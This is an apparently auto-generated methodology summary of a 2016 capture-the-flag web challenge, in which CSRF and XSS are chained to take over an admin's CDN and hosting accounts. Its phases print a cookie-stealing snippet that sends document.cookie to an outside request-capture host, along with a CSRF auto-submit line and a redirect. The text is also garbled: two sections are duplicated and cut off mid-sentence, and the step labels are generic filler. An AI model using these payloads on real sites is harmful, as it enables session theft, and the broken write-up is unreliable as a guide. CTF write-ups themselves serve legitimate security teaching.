# sol

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E9881DD590327259`
> Repository: RPISEC/HackTheVote
> Original path: 2016/web/politicianHosting/sol/solution.md
> Source: https://github.com/RPISEC/HackTheVote/blob/266fab23b441169435aa9fbaa8814cf33250b293/2016/web/politicianHosting/sol/solution.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2016
**Difficulty:** 

## Description

This challenge was preforming CSRF and XSS attacks on a user to gain control of their CDN/proxy settings and MitM their credentials for their hosting service. I will be using user id 2 and test.hosting.pwn.republican. Substitute your own. There are 3 steps: View the admin's private SSL certificate email (You might not know you need this until you did step 2) Steal the admin's CDN cookie and log in as them MitM the admin's hosting control panel 1. Request voteforme.hosting.pwn.republican as your error domain. Record the email you see in the domain: Sup3r_P4k_d0L13rs@polihost.hosting.pwn.republican 2. Create the XSS payload in the Certificate Create a CSR with openssl req -out csr -new -newkey rsa:2048 -nodes -keyout key Have the common name be test.hosting.pwn.republican, and the organizational unit be this XSS payload: "> Create a https server with a self signed certificate and use the T

## Concept

This challenge was preforming CSRF and XSS attacks on a user to gain control of their CDN/proxy settings and MitM their credentials for their hosting service. I will be using user id 2 and test.hosting.pwn.republican. Substitute your own. There are 3 steps: View the admin's private SSL certificate email (You might not know you need this until you did step 2) Steal the admin's CDN cookie and log in as them MitM the admin's hosting control panel 1. Request voteforme.hosting.pwn.republican as your error domain. Record the email you see in the domain: Sup3r_P4k_d0L13rs@polihost.hosting.pwn.republican 2. Create the XSS payload in the Certificate Create a CSR with openssl req -out csr -new -newkey rsa:2048 -nodes -keyout key Have the common name be test.hosting.pwn.republican, and the organizational unit be this XSS payload: "> Create a https server with a self signed certificate and use the T

## Objective

Reproduce the documented solution for sol and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

openssl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

document.getElementById("pwn").submit();

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

document.getElementById("pwn").submit();

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
var i = document.createElement("img");
i.src = "http://requestb.in/1mju3gg1?cookie="+encodeURIComponent(document.cookie);

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
location="https://tld.hosting.pwn.republican/manage";

## Source

- Repository: `RPISEC/HackTheVote`
- Path: `2016/web/politicianHosting/sol/solution.md`
- Commit: `266fab23b441169435aa9fbaa8814cf33250b293`
- URL: https://github.com/RPISEC/HackTheVote/blob/266fab23b441169435aa9fbaa8814cf33250b293/2016/web/politicianHosting/sol/solution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
